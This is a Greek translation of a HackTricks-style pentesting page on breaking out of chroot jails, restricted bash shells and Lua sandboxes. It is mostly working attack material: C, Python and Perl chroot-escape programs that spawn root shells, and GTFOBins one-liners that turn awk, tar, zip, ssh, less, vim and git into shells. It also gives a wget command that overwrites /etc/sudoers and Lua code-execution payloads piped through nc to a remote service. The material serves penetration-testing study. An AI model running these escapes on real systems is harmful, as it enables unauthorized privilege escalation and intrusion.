# <span class="translation-source-anchor" id="escaping-from-jails"></span>Απόδραση από περιορισμένα περιβάλλοντα (jail)

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Αναζήτηση στο** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **αν μπορείτε να εκτελέσετε οποιοδήποτε δυαδικό αρχείο με ιδιότητα «Shell»**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Αποδράσεις από chroot

Από τη [Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations): Ο μηχανισμός chroot **δεν προορίζεται για προστασία** από σκόπιμη παραποίηση από **προνομιούχους** (**root**) **χρήστες**. Στα περισσότερα συστήματα, τα περιβάλλοντα chroot δεν στοιβάζονται σωστά και τα προγράμματα που εκτελούνται σε chroot **με επαρκή δικαιώματα ενδέχεται να εκτελέσουν δεύτερο chroot για να αποδράσουν**.\
Συνήθως, αυτό σημαίνει ότι για να αποδράσετε πρέπει να είστε root μέσα στο chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> Το **εργαλείο** [**chw00t**](https://github.com/earthquake/chw00t) δημιουργήθηκε για να εκμεταλλεύεται τα ακόλουθα σενάρια και να αποδρά από το `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + τρέχων κατάλογος

> [!WARNING]
> Αν είστε **root** μέσα σε chroot, **μπορείτε να αποδράσετε** δημιουργώντας **ένα άλλο chroot**. Αυτό συμβαίνει επειδή δύο chroot δεν μπορούν να συνυπάρχουν (στο Linux), οπότε αν δημιουργήσετε έναν φάκελο και μετά **δημιουργήσετε ένα νέο chroot** σε αυτόν τον νέο φάκελο, ενώ **βρίσκεστε έξω από αυτόν**, θα βρεθείτε πλέον **έξω από το νέο chroot** και, επομένως, στο σύστημα αρχείων.
>
> Αυτό συμβαίνει επειδή συνήθως το chroot ΔΕΝ μεταφέρει τον τρέχοντα κατάλογο εργασίας σας στον καθορισμένο κατάλογο, οπότε μπορείτε να δημιουργήσετε ένα chroot, αλλά να βρίσκεστε έξω από αυτό.<sup>[[4]](#references)[[5]](#references)</sup>

Συνήθως δεν θα βρείτε το δυαδικό αρχείο `chroot` μέσα σε ένα chroot jail, αλλά **θα μπορούσατε να μεταγλωττίσετε, να ανεβάσετε και να εκτελέσετε** ένα δυαδικό αρχείο:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + αποθηκευμένο FD

> [!WARNING]
> Αυτό είναι παρόμοιο με την προηγούμενη περίπτωση, αλλά εδώ ο **επιτιθέμενος αποθηκεύει έναν περιγραφέα αρχείου για τον τρέχοντα κατάλογο** και στη συνέχεια **δημιουργεί το chroot σε έναν νέο φάκελο**. Τέλος, καθώς έχει **πρόσβαση** σε αυτό το **FD** **έξω** από το chroot, αποκτά πρόσβαση σε αυτό και **αποδρά**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### Root + fork + UDS (Unix Domain Sockets)

> [!WARNING]
> Οι περιγραφείς αρχείων (FD) μπορούν να μεταβιβαστούν μέσω Unix Domain Sockets, επομένως:
>
> - Δημιουργήστε μια θυγατρική διεργασία (fork)
> - Δημιουργήστε UDS, ώστε η γονική και η θυγατρική διεργασία να μπορούν να επικοινωνούν
> - Εκτέλεση του chroot σε θυγατρική διεργασία, σε διαφορετικό φάκελο
> - Στη γονική διεργασία, δημιουργήστε ένα FD για έναν φάκελο που βρίσκεται έξω από το chroot της νέας θυγατρικής διεργασίας
> - Περάστε αυτό το FD στη θυγατρική διεργασία μέσω του UDS
> - Η θυγατρική διεργασία εκτελεί chdir σε αυτό το FD και, επειδή βρίσκεται έξω από το chroot της, θα διαφύγει από το jail.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + Προσάρτηση

> [!WARNING]
>
> - Προσάρτηση της συσκευής root (/) σε έναν κατάλογο μέσα στο chroot
> - Μετάβαση με chroot σε αυτόν τον κατάλογο
>
> Αυτό είναι εφικτό στο Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Προσάρτηση του procfs σε έναν κατάλογο μέσα στο chroot (αν δεν είναι ήδη προσαρτημένο)
> - Αναζητήστε ένα PID με διαφορετική εγγραφή root/cwd, όπως: /proc/1/root
> - Μετάβαση με chroot σε αυτήν την εγγραφή.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>Root(?) + Διακλάδωση

> [!WARNING]
>
> - Δημιουργήστε μια διεργασία Fork (θυγατρική διεργασία), εκτελέστε chroot σε διαφορετικό φάκελο, βαθύτερα στο FS, και κάντε CD σε αυτόν
> - Από τη γονική διεργασία, μετακινήστε τον φάκελο στον οποίο βρίσκεται η θυγατρική διεργασία σε έναν φάκελο πριν από το chroot των θυγατρικών
> - Αυτή η θυγατρική διεργασία θα βρεθεί έξω από το chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Το αν μια διεργασία μπορεί να συνδεθεί με `ptrace` εξαρτάται από τα διαπιστευτήρια, τις δυνατότητες και τα ενεργοποιημένα αρθρώματα ασφαλείας, όπως το Yama· επομένως, η αποσφαλμάτωση από χρήστη με το ίδιο όνομα χρήστη ενδέχεται να περιορίζεται από την πολιτική του συστήματος.<sup>[[8]](#references)</sup>
> - Αν επιτρέπεται η σύνδεση, μπορείτε να χρησιμοποιήσετε ptrace σε μια διεργασία και να εκτελέσετε shellcode μέσα σε αυτήν ([δείτε αυτό το παράδειγμα](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Jail Bash

### <span class="translation-source-anchor" id="enumeration"></span>Καταμέτρηση

Λάβετε πληροφορίες για το jail:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>Τροποποίηση του PATH

Ελέγξτε αν μπορείτε να τροποποιήσετε τη μεταβλητή περιβάλλοντος PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>Χρήση του vim

Αν είναι διαθέσιμο το Vim, ορίστε την επιλογή `shell` σε ένα κέλυφος που μπορείτε να εκτελέσετε και καλέστε την εντολή `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Σελιδοποιητές και προβολείς βοήθειας

Πολλά περιορισμένα περιβάλλοντα εξακολουθούν να διαθέτουν **σελιδοποιητές** ή **προβολείς βοήθειας** . Συνήθως είναι ευκολότερο να τους εκμεταλλευτείτε απ’ ό,τι να προσπαθήσετε να ανακατασκευάσετε το `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Αν είναι διαθέσιμο το `git`, η επιλογή `--paginate` στέλνει την έξοδο στο `less` ή στο `$PAGER`, κάτι χρήσιμο όταν είναι διαθέσιμη μια διαφυγή από τον σελιδοποιητή.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Συνηθισμένες εντολές μίας γραμμής GTFOBins

Μόλις μάθετε ποια εκτελέσιμα είναι προσβάσιμα, δοκιμάστε πρώτα τα προφανή εργαλεία εκκίνησης κελύφους:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Αν μπορείτε μόνο να **εισάγετε ορίσματα** σε μια επιτρεπόμενη εντολή (αντί να την εκτελείτε ελεύθερα), ελέγξτε επίσης το **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Δημιουργία σεναρίου

Ελέγξτε αν μπορείτε να δημιουργήσετε ένα εκτελέσιμο αρχείο με περιεχόμενο το _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>Λήψη του bash μέσω SSH

Αν συνδέεστε μέσω SSH, συχνά μπορείτε να ζητήσετε από τον διακομιστή να εκτελέσει ένα **διαφορετικό πρόγραμμα** αντί για το περιορισμένο κέλυφος σύνδεσης.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Αν το `ssh` είναι ένα από τα λίγα εκτελέσιμα που επιτρέπονται τοπικά, θυμηθείτε ότι μπορεί επίσης να αξιοποιηθεί ως **GTFOBin**· οι επιλογές του `LocalCommand` και `ProxyCommand` εκτελούν βοηθητικές εντολές που έχουν ρυθμιστεί τοπικά.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Δήλωση

Στο Bash, μια αναφορά ονόματος ανακατευθύνει τις αναθέσεις σε μια άλλη μεταβλητή, ενώ η προσθήκη ενός στοιχείου στο `BASH_CMDS` προσθέτει αυτή την εντολή στον εσωτερικό πίνακα κατακερματισμού εντολών του Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Η επιλογή `-O` του Wget γράφει το περιεχόμενο που λήφθηκε στο καθορισμένο αρχείο εξόδου· αν η διαδρομή είναι εγγράψιμη, μπορεί έτσι να αντικατασταθεί ένα αρχείο όπως το `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Περιβλήματα περιορισμένου κελύφους (`git-shell`, `rssh`, `lshell`)

Ορισμένα περιβάλλοντα δεν σας τοποθετούν σε ένα απλό `rbash`, αλλά σε **περιβλήματα** όπως τα `git-shell`, `rssh` ή `lshell`:

- Το `git-shell` δέχεται μόνο εντολές Git από την πλευρά του διακομιστή, καθώς και οτιδήποτε υπάρχει μέσα στο `~/git-shell-commands/`. Αν υπάρχει αυτός ο κατάλογος, εκτελέστε `help` για να δείτε τις επιτρεπόμενες προσαρμοσμένες ενέργειες. Αν μπορείτε να **γράψετε** εκεί, οποιοδήποτε εκτελέσιμο τοποθετηθεί σε αυτόν τον κατάλογο θα είναι προσβάσιμο.<sup>[[3]](#references)</sup>
- Τα `rssh` / `lshell` συνήθως επιτρέπουν μόνο λειτουργίες τύπου `scp`, `sftp`, `rsync` ή Git. Σε αυτές τις περιπτώσεις, εστιάστε πρώτα σε **μηχανισμούς εγγραφής αρχείων** : ανεβάστε το `authorized_keys`, ένα αρχείο εκκίνησης κελύφους ή ένα βοηθητικό σενάριο σε μια εγγράψιμη τοποθεσία και, στη συνέχεια, επανασυνδεθείτε με `ssh -t ...`.
- Αν το περίβλημα φιλτράρει μόνο τη γραμμή εντολής, απαριθμήστε τα προσβάσιμα εκτελέσιμα και, στη συνέχεια, επιστρέψτε στα **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Άλλα κόλπα

Δείτε επίσης:

- [**Fireshell Security - Τεχνικές παράκαμψης του περιορισμένου κελύφους Linux**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Παράκαμψη περιορισμένων κελυφών Linux**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Ενδιαφέρουσα μπορεί να είναι και η σελίδα:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Απομονωμένα περιβάλλοντα Python

Κόλπα για την έξοδο από απομονωμένα περιβάλλοντα Python στην ακόλουθη σελίδα:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Απομονωμένα περιβάλλοντα Lua

Σε αυτήν τη σελίδα μπορείτε να βρείτε τις καθολικές συναρτήσεις στις οποίες έχετε πρόσβαση μέσα στη Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Οι τυπικές συναρτήσεις `load`, `string.char` και `os.execute` μπορούν να δημιουργήσουν και να εκτελέσουν αυτό το τμήμα κώδικα, όταν είναι διαθέσιμες.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Μπορείτε επίσης να ανακτήσετε μια συνάρτηση πίνακα με τη `rawget` αντί να χρησιμοποιήσετε σύνταξη τελείας.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Χρησιμοποιήστε τη `pairs` για να απαριθμήσετε τα στοιχεία ενός πίνακα βιβλιοθήκης.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Η σειρά με την οποία η `pairs` απαριθμεί τους δείκτες ενός πίνακα δεν είναι καθορισμένη, επομένως μην βασίζεστε στην εμφάνιση κάποιας συγκεκριμένης συνάρτησης πρώτη. Αν χρειάζεται να εκτελέσετε μία συγκεκριμένη συνάρτηση, μπορείτε να πραγματοποιήσετε επίθεση ωμής βίας φορτώνοντας διαφορετικά περιβάλλοντα Lua και καλώντας την πρώτη συνάρτηση της βιβλιοθήκης.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Λήψη διαδραστικού κελύφους Lua**: Αν βρίσκεστε μέσα σε ένα περιορισμένο κέλυφος Lua, μπορείτε να αποκτήσετε ένα νέο κέλυφος Lua (ελπίζουμε χωρίς περιορισμούς) καλώντας τη `debug.debug()`, η οποία εισέρχεται σε διαδραστική λειτουργία.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Chw00t: Πώς να ξεφύγετε από διάφορες λύσεις chroot (Bucsay Balazs, ομιλία και διαφάνειες DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Εγχειρίδιο αναφοράς GNU Bash – Το περιορισμένο κέλυφος](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – εργαλείο διαφυγής από chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Τεκμηρίωση Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Ενσωματωμένες εντολές Bash – Εγχειρίδιο αναφοράς του GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Μεταβλητές Bash – Εγχειρίδιο αναφοράς του GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Εγχειρίδιο GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – σελίδα εγχειριδίου OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – σελίδα εγχειριδίου OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Εγχειρίδιο αναφοράς Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: Κατάλογος διανυσμάτων εκμετάλλευσης έγχυσης ορισμάτων](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
